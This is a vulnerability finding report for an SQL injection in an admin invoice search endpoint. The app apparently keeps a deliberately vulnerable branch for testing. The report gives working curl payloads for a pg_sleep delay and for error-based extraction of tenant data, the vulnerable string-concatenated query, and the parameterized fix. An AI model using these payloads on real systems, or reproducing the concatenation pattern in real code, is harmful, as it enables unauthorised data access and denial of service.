# V-12 — SQL Injection in Admin Search

| Field | Value |
|---|---|
| **Severity** | Critical |
| **CVSS 3.1** | 8.8 High (`AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`) |
| **Rating note** | Rated Critical, one band above the score, because the search box reaches the database that holds every tenant's lending data. The earlier score of 9.8 assumed no login, but the endpoint needs one. Integrity is scored on the app role's write privileges; a write was not demonstrated. |
| **CWE** | CWE-89 — SQL Injection |
| **Endpoint** | `GET /api/v1/admin/search` |
| **Component** | `target-app/src/admin/routes.js` |
| **Status** | Fixed on `main`. See [Status](#status). |

## Status

**Branch `main`:** fixed and retested. The search term is a bound parameter and LIKE wildcards are escaped. Errors are generic, which also closes V-15.

- **Code:** [`target-app/src/admin/routes.js`](../../../lendstack/target-app/src/admin/routes.js)
- **Tests** in [`target-app/test/webapp.test.js`](../../../lendstack/target-app/test/webapp.test.js): "V-12: quotes and wildcards are searched for as plain text"; "V-12: search returns matching invoices of the tenant"; "V-15: errors do not carry database details"

**Branch `vulnerable`:** still open. That branch keeps the code this finding describes.

The rest of this page describes the original code.

## Summary
The admin invoice search endpoint concatenates the user-supplied `q` parameter directly into the SQL query. This allows any authenticated user to execute arbitrary SQL commands, extract sensitive data via error-based oracles, and cause Denial of Service (DoS).

## Evidence
1. Baseline (no injection): 
   curl -s -H "Authorization: Bearer $TOKEN_A" --data-urlencode "q=INV" -G "localhost:3000/api/v1/admin/search"
   Returns 200 in approx 30ms.

2. Time-based blind DoS:
   curl -s -H "Authorization: Bearer $TOKEN_A" --data-urlencode "q=x%' OR (SELECT 1 FROM pg_sleep(5)) = 1--" -G "localhost:3000/api/v1/admin/search"
   Response is delayed by approx 5000ms.

3. Error-based data extraction:
   curl -s -H "Authorization: Bearer $TOKEN_A" --data-urlencode "q=x%' OR 1=CAST((SELECT number FROM invoices WHERE tenant_id='a0000001-0000-4000-8000-000000000001' LIMIT 1) AS INTEGER)--" -G "localhost:3000/api/v1/admin/search" | jq .
   Returns a 500 error leaking tenant data: invalid input syntax for type integer: "INV-A-1001".

## Root Cause
The admin/routes.js file uses string concatenation instead of parameterized queries:
const sql = `SELECT id, number, amount_cents, status FROM invoices WHERE number LIKE '%${q}%' ORDER BY created_at DESC LIMIT 50`;
await client.query(sql);

## Fix
Use parameterized queries:
const { rows } = await client.query(
  `SELECT id, number, amount_cents, status FROM invoices WHERE number LIKE $1 ORDER BY created_at DESC LIMIT 50`,
  [`%${q}%`]
);
Also fix V-15 (Information Disclosure) by removing `detail: e.message` from the catch block.
